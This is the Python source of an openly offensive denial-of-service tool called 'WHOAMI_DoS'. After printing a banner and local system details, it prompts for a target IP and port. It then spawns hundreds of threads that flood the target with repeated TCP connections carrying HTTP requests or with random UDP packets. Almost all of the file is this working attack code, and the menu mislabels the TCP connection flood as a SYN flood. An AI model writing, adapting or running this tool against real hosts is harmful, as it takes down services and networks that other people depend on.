import socket
import threading
import time
import os
import sys
import random
from colorama import Fore, Style, init

init(autoreset=True)

class WHOAMI_DoS:
    def __init__(self):
        self.running = True
        self.active_threads = 0
        self.lock = threading.Lock()

    @staticmethod
    def print_header():
        print(f"""{Fore.RED}
██╗    ██╗██╗  ██╗ ██████╗  █████╗ ███╗   ███╗██╗
██║    ██║██║  ██║██╔═══██╗██╔══██╗████╗ ████║██║
██║ █╗ ██║███████║██║   ██║███████║██╔████╔██║██║
██║███╗██║██╔══██║██║   ██║██╔══██║██║╚██╔╝██║██║
╚███╔███╔╝██║  ██║╚██████╔╝██║  ██║██║ ╚═╝ ██║██║
 ╚══╝╚══╝ ╚═╝  ╚═╝ ╚═════╝  ╚═╝  ╚═╝╚═╝     ╚═╝╚═╝
{Style.RESET_ALL}
Version 5.3.0
""")

    @staticmethod
    def print_system_info():
        try:
            print(f"{Fore.GREEN}[+] SYSTEM INFO:{Style.RESET_ALL}")
            uname_res = os.uname()
            print(f" Hostname: {Fore.WHITE}{uname_res.nodename}")
            print(f" OS: {Fore.WHITE}{uname_res.sysname} {uname_res.release}")
            print(f" Arch: {Fore.WHITE}{uname_res.machine}")
        except Exception as e:
            print(f"System Info Error: {e}")

    def get_local_ip(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(1)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            return "Unknown"

    def tcp_flood(self, target, port):
        try:
            while self.running:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(0.1)
                    s.connect((target, port))
                    s.send(b"GET / HTTP/1.1\r\nHost: " + target.encode() + b"\r\n\r\n")
                    s.close()
                    with self.lock:
                        self.active_threads += 1
                except:
                    pass
        except:
            pass

    def udp_flood(self, target, port):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            while self.running:
                try:
                    payload = os.urandom(random.randint(100, 1024))
                    s.sendto(payload, (target, port))
                    with self.lock:
                        self.active_threads += 1
                except:
                    pass
            s.close()
        except:
            pass

    def run_attack(self, mode, target, port):
        print(f"{Fore.CYAN}[*] Initiating {mode.upper()} Assault on {target}:{port}...")
        print(f"{Fore.YELLOW}[*] Threads spawning: 1000+ | Press Ctrl+C to stop.{Style.RESET_ALL}")

        self.active_threads = 0
        threads = []
        
        thread_count = 1000 if mode == "TCP" else 800
        try:
            for _ in range(thread_count):
                t = threading.Thread(target=self.tcp_flood if mode == "TCP" else self.udp_flood, args=(target, port))
                t.daemon = True
                t.start()
                threads.append(t)

            while self.running:
                if int(time.time() * 100) % 10 == 0:
                    with self.lock:
                        print(f"{Fore.RED}[!] Active Threads: {self.active_threads} | Target: {target}:{port}")
                time.sleep(0.5)

        except KeyboardInterrupt:
            self.running = False
            print(f"\n{Fore.RED}[-] Attack halted.{Style.RESET_ALL}")

    def main_menu(self):
        self.print_header()
        self.print_system_info()
        print(f"{Fore.CYAN}[+] Local IP: {self.get_local_ip()}")
        
        try:
            target = input(f"{Fore.WHITE}Enter Target IP: {Style.RESET_ALL}")
            port_str = input(f"{Fore.WHITE}Enter Target Port (Default 80): {Style.RESET_ALL}")
            port = int(port_str) if port_str else 80

            print(f"\n{Fore.YELLOW}Select Attack Mode:{Style.RESET_ALL}")
            print(f"1. {Fore.RED}TCP SYN Flood{Style.RESET_ALL} (High Impact)")
            print(f"2. {Fore.MAGENTA}UDP Blast{Style.RESET_ALL} (Bandwidth Crush)")
            
            choice = input(f"{Fore.WHITE}> {Style.RESET_ALL}")
            
            if choice == "1":
                self.run_attack("TCP", target, port)
            elif choice == "2":
                self.run_attack("UDP", target, port)
            else:
                print(f"{Fore.RED}[-] Invalid selection.{Style.RESET_ALL}")

        except KeyboardInterrupt:
            print(f"\n{Fore.RED}[-] Interrupted.{Style.RESET_ALL}")
        except ValueError:
            print(f"{Fore.RED}[-] Invalid port.{Style.RESET_ALL}")

if __name__ == "__main__":
    try:
        tool = WHOAMI_DoS()
        tool.main_menu()
    except KeyboardInterrupt:
        sys.exit(0)
